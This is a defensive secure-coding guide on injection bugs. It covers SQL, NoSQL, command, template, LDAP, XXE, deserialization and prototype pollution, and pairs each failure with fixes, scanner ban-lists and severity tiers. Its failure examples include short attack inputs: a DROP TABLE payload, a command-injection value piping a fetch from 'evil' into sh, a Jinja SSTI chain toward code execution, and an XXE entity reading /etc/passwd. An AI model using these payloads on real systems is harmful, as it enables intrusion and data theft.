# Injection

## What it is

Injection is any class of bug where attacker-controlled data is parsed by an interpreter that the developer didn't intend it to reach. The interpreter varies — SQL engine, shell, template engine, LDAP server, OS command parser, deserializer — but the failure mode is identical: **the data crosses into the code plane**. The fix is identical too: **parameterization, allowlisting, or refusal to interpret at all**.

This doc covers SQL, NoSQL, command, template, and LDAP injection, plus XXE and insecure deserialization (folded per CONTRACTS.md §3).

## How it fails

- **SQL via string concat**: `db.query("SELECT * FROM users WHERE name='" + req.body.name + "'")` → `'; DROP TABLE users;--` drops the table. Ban-list `no-sql-template-literal`.
- **NoSQL operator injection**: `db.users.find({ name: req.body.name })` and the attacker sends `{"name": {"$ne": null}}` to match every record.
- **Command injection via shell-true**: `exec(\`convert ${userPath} out.png\`)` → `userPath = "x; curl evil/...|sh"` runs both. Ban-list `no-shell-true-with-template`.
- **Template (SSTI)**: `Twig` / `Jinja` / `Handlebars` rendering with `template.render(user_input)` instead of `template.render(template_str, context=user_input)`. Jinja: `{{ 7*7 }}` returning `49` confirms; then `{{ ''.__class__.__mro__[1].__subclasses__() }}` walks to RCE.
- **LDAP**: `(uid=" + username + ")"` → username `*)(uid=*` opens auth bypass.
- **XXE**: an XML parser with `EXTERNAL_GENERAL_ENTITIES` on; `<!ENTITY x SYSTEM "file:///etc/passwd">` exfiltrates files.
- **Insecure deserialization (Python `pickle`)**: any `pickle.loads(user_input)` is RCE — the format is Turing complete. Ban-list `no-pickle-loads-user-input`.
- **YAML unsafe load**: `yaml.load(open(f))` without `SafeLoader` constructs arbitrary Python objects. Ban-list `no-yaml-unsafe-load`.
- **Jackson default typing**: `mapper.enableDefaultTyping()` lets an attacker embed `@class` hints that instantiate any classpath class. Ban-list `no-jackson-default-typing`.
- **Prototype pollution via merge**: `_.merge({}, req.body)` lets the attacker add `__proto__` keys; subsequent lookups on unrelated objects return attacker-controlled values. Ban-list `no-prototype-pollution-merge`.
- **`eval` / `new Function` / `setTimeout("string")` / `require(req.body.mod)`** — all RCE on any tainted argument. Ban-list `no-eval`, `no-function-constructor`, `no-settimeout-string`, `no-require-user-input`.

## How to detect

- **Static (source review)**:
  - `node skill/scripts/ban-check.mjs <dir>` — flags every entry above.
  - `node skill/scripts/taint-grep.mjs <dir>` — flows from `req.body|req.query|req.params|request.GET|request.POST|params[]` to `query|execute|exec|eval|render|spawn|child_process`.
  - Grep for `?` placeholders missing: `grep -RE "execute\\(\\s*[\"'\`].*\\+|query\\(\\s*[\"'\`].*\\+"`.
- **Live (probe)**:
  - Don't. Probing injection sites is active testing — route to Burp/ZAP/sqlmap with authorization.

## How to fix

### Input validation

Validate **type and shape** at the boundary. A `username` is `^[a-zA-Z0-9_-]{3,32}$`, not "whatever the user typed." This is defense in depth, not a substitute for the actual fix (which is always **stop interpreting**).

### Output encoding

For **template injection** specifically: never pass user input as the **template string**. Pass it as **template data** to a fixed template:

```python
# WRONG: user controls the template
template = Template(user_input); template.render(name="Alice")
# RIGHT: user is data; template is fixed
template = Template("Hello {{ name }}"); template.render(name=user_input)
```

### SQL — parameterized queries

**Express (with `pg`)**:
```js
const { rows } = await pool.query('SELECT * FROM users WHERE email = $1', [email]);
// NEVER: `SELECT * FROM users WHERE email = '${email}'`
```

**Next.js (Prisma)**:
```ts
const user = await prisma.user.findUnique({ where: { email } });
// Or raw with placeholders: prisma.$queryRaw`SELECT * FROM users WHERE email = ${email}`
// The tagged template `$queryRaw` is parameterized; $queryRawUnsafe is not — avoid.
```

**Django**:
```python
User.objects.filter(email=email)
# Or raw with params: User.objects.raw('SELECT * FROM users WHERE email = %s', [email])
```

**Flask (SQLAlchemy)**:
```python
db.session.execute(text('SELECT * FROM users WHERE email = :email'), {'email': email})
# Or ORM: User.query.filter_by(email=email).first()
```

**FastAPI (SQLAlchemy)**:
```python
def get_user(db: Session, email: str):
    return db.query(User).filter(User.email == email).first()
```

**Rails (ActiveRecord)**:
```ruby
User.where(email: params[:email])           # parameterized
User.where('email = ?', params[:email])     # parameterized
# NEVER: User.where("email = '#{params[:email]}'")
```

**Spring (JPA + JPQL)**:
```java
@Query("SELECT u FROM User u WHERE u.email = :email")
User findByEmail(@Param("email") String email);
// JdbcTemplate: jdbc.queryForObject("SELECT * FROM users WHERE email = ?", User.class, email)
```

### NoSQL — typecast and allowlist operators

**Express (MongoDB)**:
```js
import { ObjectId } from 'mongodb';
const id = ObjectId.createFromHexString(req.params.id);  // throws on bad input
const user = await db.collection('users').findOne({ _id: id });
// Never pass req.body straight through: db.users.find(req.body)
```

### Command — argv arrays, not shell strings

**Express**:
```js
import { execFile } from 'node:child_process';
execFile('convert', [userPath, 'out.png'], (err, stdout) => { ... });
// NEVER exec(`convert ${userPath} out.png`)  -- shell=true with interpolation
```

**Python (any framework)**:
```python
import subprocess, shlex
subprocess.run(['convert', user_path, 'out.png'], check=True)  # argv array, no shell
# If shell is unavoidable: subprocess.run(['sh', '-c', cmd], ...) where cmd is hardcoded.
```

### Template — render fixed templates with data

**Jinja (Flask/FastAPI/Django w/ Jinja2)**: pass user input via context, not as `Template(user_input)`. Keep `autoescape=True`.

### LDAP — escape DN/filter components

**Spring (LdapTemplate)**: use `LdapEncoder.filterEncode(username)` before assembling a filter. Better: prefer `LdapQueryBuilder.where("uid").is(username)`.

### XXE — disable external entities

**Java**:
```java
XMLInputFactory f = XMLInputFactory.newFactory();
f.setProperty(XMLInputFactory.SUPPORT_DTD, false);
f.setProperty("javax.xml.stream.isSupportingExternalEntities", false);
```

**Python (`defusedxml`)**:
```python
from defusedxml.ElementTree import fromstring
tree = fromstring(xml_bytes)  # blocks DTD/entities by default
```

**Node (`fast-xml-parser`)**: it has no DTD/entity resolution — safe by default. Avoid `libxmljs`/`sax` configurations that enable entities.

### Insecure deserialization — pick a safe format

- Python: switch from `pickle` to JSON (or `msgpack` for binary). Reserve `pickle` for trusted, same-process state only.
- Java/Jackson: never `enableDefaultTyping`. If polymorphism is required, register a `PolymorphicTypeValidator` with an explicit class allowlist.
- Ruby `Marshal.load`, PHP `unserialize` — same story; both are RCE on tainted input.

## Severity criteria

Cite the [severity ladder](../../SECURITY.md#severity-ladder) by tier name.

- Unauthenticated SQLi / RCE / SSTI / pickle / Jackson default-typing → **P0**.
- Authenticated SQLi / command injection / LDAP bypass on admin path → **P1**.
- NoSQL operator injection that exposes data behind auth → **P1**.
- XXE on an authenticated XML-parsing endpoint with external entities resolvable → **P1**.
- Prototype pollution with no confirmed downstream sink → **P2** hardening (promotes to **P1** with a confirmed gadget chain).

## References

- OWASP: [Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Injection_Prevention_Cheat_Sheet.html)
- OWASP: [SQL Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)
- OWASP: [Deserialization Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html)
- OWASP: [XML External Entity Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html)
- CWE-89 (SQLi), CWE-78 (OS command), CWE-94 (code injection), CWE-611 (XXE), CWE-502 (deserialization), CWE-1321 (prototype pollution).
